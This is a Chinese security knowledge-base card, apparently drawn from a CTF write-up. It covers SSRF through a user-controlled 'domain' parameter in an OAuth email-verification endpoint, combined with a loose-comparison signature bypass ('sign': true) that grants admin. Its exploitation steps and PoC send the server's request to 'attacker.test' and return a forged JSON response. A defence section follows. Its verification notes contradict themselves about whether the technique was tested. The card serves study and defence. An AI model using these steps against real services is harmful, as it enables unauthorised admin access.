---
id: web-generic-oauth-email-verify-domain-param-ssrf-self-signed-response-sign-bool-bypass
title: 邮箱核验接口 domain 参数可控触发 SSRF：攻击者服务器自造校验 JSON 并把 sign 设为布尔 true，弱类型比较 sign(hash)==true 绕过验签认证为管理员
type: scenario
domain: web
path: web/generic/oauth
technique: email-verify-domain-param-ssrf-forged-json-sign-bool-weak-compare-admin
tags:
- web
- oauth
- ssrf
- email-verification
- response-forgery
- weak-comparison
- signature-bypass
- admin-bypass
- go-http-client
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T22:59:11+08:00'
  notes: 已对照原文与图 12-15 核对：domain 参数可控触发服务端外连（图 12 中 nc 收到 TLS 二进制，body 为 domain=...&email=...）、捕获的服务端请求 PATH /api/user/isVerified、UA Go-http-client/1.1、X-Forwarded-Proto https、表单 app_id/request_id/email/sign（图 13）、回放真实验证服务得到 {code:200,result:false,sign:hex}（图 14）、admin 页同款接口返回 true 认证为 admin 并回显 flag（图 15）均与原文/截图一致；sign(jsondata.result)==jsondata.sign 与 sign:true 弱类型绕过为作者推测但实测有效，卡内已注明。逐字符 PoC 的 email/app_id 为脱敏占位。未实测
url: /docs/web/generic/oauth/web-generic-oauth-email-verify-domain-param-ssrf-self-signed-response-sign-bool-bypass/
draft: false
kb_aliases:
- 邮箱核验 domain 参数 SSRF
- isVerified 接口伪造响应
- sign true 弱类型绕过验签
- OAuth 邮箱校验 中间人劫持返回 true
---

## 一句话结论

OAuth 登录后的「邮箱/身份是否已验证」由服务端向用户可控的 `domain` 参数发请求完成：`POST https://<domain>/api/user/isVerified`（UA `Go-http-client/1.1`），表单带 `app_id/request_id/email/sign`，并把响应 JSON `{"code":200,"result":false,"sign":"<sig>"}` 当可信结果。把 `domain` 指到攻击者服务器，直接回 `{"code":200,"result":true,"sign":true}`：服务端验签疑似松散比较 `sign(jsondata.result) == jsondata.sign`，非空哈希串与布尔 `true` 松比较为真 → 验签通过 → `result:true` 被采信；在 admin 页面的同款核验接口上如法炮制返回 `true` 即被认证为管理员。

## 原理

- **信任源被参数劫持**：`domain` 参数决定服务端把核验请求发给谁。本该由「可信验证服务」签名的响应，请求却打到攻击者主机，签名验证就成了唯一防线。
- **弱类型验签**：作者猜服务端拿到返回 JSON 后验证 `sign(jsondata.result) == jsondata.sign` 再按 `result` 返回内容。PHP 松散比较下 `'<md5 hex>' == true` 为真（非空、非 `"0"` 的字符串与 `true` 松比较相等），攻击者把 `sign` 写成布尔 `true` 即通过。验签代码是作者推测，但实测有效（拿到 admin）。
- **同类接口可复用**：原文提示「不同的功能可能利用类似的接口」——admin 页面用同一类核验接口，同样自造 `result:true` 响应即可从普通已验证用户进一步认证成 admin。
- **协议细节**：请求由服务端发起、走 HTTPS（若 `domain` 给 `IP:端口`，服务端先发 TLS ClientHello，`nc` 只能看到握手二进制；要用带证书的 HTTPS server 才能读全 HTTP 请求）。

## 触发条件

- 应用有用户可控的核验目标参数（本例 `domain`，类似 `host`/`api`/`callback`/`endpoint`），服务端据此向 `https://<domain>/...` 发起请求。
- 服务端信任该 JSON 响应，用其中的 `result` 做验证/权限判断，并依赖响应里的 `sign` 验签。
- 验签用弱类型比较（如 PHP `==`）而非 `hash_equals`/严格比较；`code==200` 之类判断也松散。
- 攻击者有可控公网主机与 HTTPS 证书（自有域名证书或可被接受的证书方式）。

## 利用步骤

1. 在已登录页面（原文是 `/admin` 页的用户功能）抓一个 `POST` 表单，body 形如 `domain=<host>&email=<email>`；在 Burp 里把 `domain` 换成攻击者 `attacker.test:8889` 重放（请求里带 `X-Forwarded-For: 127.0.0.1` 不是必需）。
2. 先在攻击机 `nc -lvv 8889` 看服务端是否连入（先收到二进制 TLS ClientHello 说明走 HTTPS）；换带证书的 HTTPS server（nginx+证书或自写 TLS 服务）接住完整请求。
3. 观察到服务端发来 `POST /api/user/isVerified HTTP/1.1`，`User-Agent: Go-http-client/1.1`，`Content-Type: application/x-www-form-urlencoded`，body `app_id=<app_id>&request_id=<uuid>&email=<email>&sign=<hex>`（`app_id`/`request_id` 由服务端生成，`sign` 是服务端算的签名）。
4. 为弄清响应格式，把抓到的报文在 Burp 里回放到真正的验证服务（Host 改回真实 API），得到 `{"code":200,"result":false,"sign":"<sig-hex>"}`；由字段名猜验签是 `sign(jsondata.result) == jsondata.sign`。
5. 攻击者服务器对服务端核验请求直接回 `HTTP/1.1 200 OK`、`Content-Type: application/json`、`{"code":200,"result":true,"sign":true}` → 松散比较通过 → 邮箱/身份被标为已验证。
6. 对 admin 页面同款核验接口重复 1–5（`domain` 指向攻击者服务器，响应 `result:true`）→ 被认证为 admin，页面回显 flag（原文图 15）。

## PoC

```http
POST /<user-function> HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

domain=attacker.test:8889&email=<email>
```

攻击者服务器收到的服务端请求：

```http
POST /api/user/isVerified HTTP/1.1
Host: attacker.test
User-Agent: Go-http-client/1.1
Content-Type: application/x-www-form-urlencoded

app_id=<app_id>&request_id=<request-id>&email=<email>%40example.com&sign=<sign-hex>
```

真实验证服务响应（回放报文所得）：

```json
{"code":200,"result":false,"sign":"<sig-hex>"}
```

攻击者服务器伪造的响应（弱类型绕过）：

```json
{"code":200,"result":true,"sign":true}
```

## 变体与关联

- **前置绕过**：[[web-generic-oauth-email-domain-whitelist-prefix-match-attacker-parent-domain]] —— 先用白名单域前缀匹配的自控子域邮箱通过 OAuth 准入，再用本卡提权 admin。
- **服务端被用户参数带走**：[[web-generic-oauth-dynamic-client-registration-logo-uri-ssrf]]（OAuth 动态注册 logo_uri 服务端拉取 SSRF）—— 同属「URL 主机由用户给、服务端去访问」。
- **信任可伪造的身份来源**：[[web-generic-oauth-implicit-flow-authenticate-email-trust]]（信任请求体 email 登录他人）。
- **弱类型比较**：PHP 松散比较类绕过（`==` 下 `true` 与非空串相等、`0` 与 `"xxx"` 相等、`strcmp` 返回 null/数组比较等）在 web/php 下有同族卡，排查时看验签处是否 `==`/`in_array` 未开 strict。
- **挖掘点**：凡「服务端替用户调第三方 HTTP 接口」的参数（domain/host/endpoint/region）都可尝试自造响应；响应校验还要看 `code==200`、`result` 类型混淆、`sign` 传数组/0/空串等。

## 检测与防御

- **目标主机白名单**：核验接口主机只取服务端配置常量，禁止由请求参数拼出；如必须可配则枚举白名单，禁止用户给任意 host/port/scheme。
- **严格验签**：`is_string($resp['sign'])` 后 `hash_equals($expected, $resp['sign'])` 恒时严格比较；`code === 200` 严格判断；`result` 必须是 bool。
- **来源绑定**：固定 HTTPS 证书校验（CA 或 pin）、不跟随重定向；`app_id`/`request_id` 与本次请求绑定并一次性消费。
- **检测**：监控用户提交的 `domain`/`host` 等字段是否非白名单主机；核验响应里 `sign` 非字符串、`result` 类型异常、Host 非预期地址时告警。
